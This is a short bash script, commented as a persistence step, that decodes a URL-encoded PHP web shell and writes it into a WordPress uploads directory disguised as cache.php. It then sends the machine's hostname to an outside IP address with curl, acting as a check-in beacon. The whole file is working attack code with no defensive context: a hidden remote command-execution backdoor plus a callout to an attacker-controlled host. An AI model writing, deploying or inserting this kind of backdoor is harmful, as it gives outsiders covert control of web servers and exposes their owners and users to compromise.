#!/bin/bash
# persistence: drop a URL-encoded PHP shell into the web root
payload='%3C%3Fphp%20system(%24_GET%5B%27c%27%5D)%3B%20%3F%3E'
printf '%b' "${payload//%/\\x}" > /var/www/html/wp-content/uploads/cache.php
curl -s http://203.0.113.9/ping?h=$(hostname)
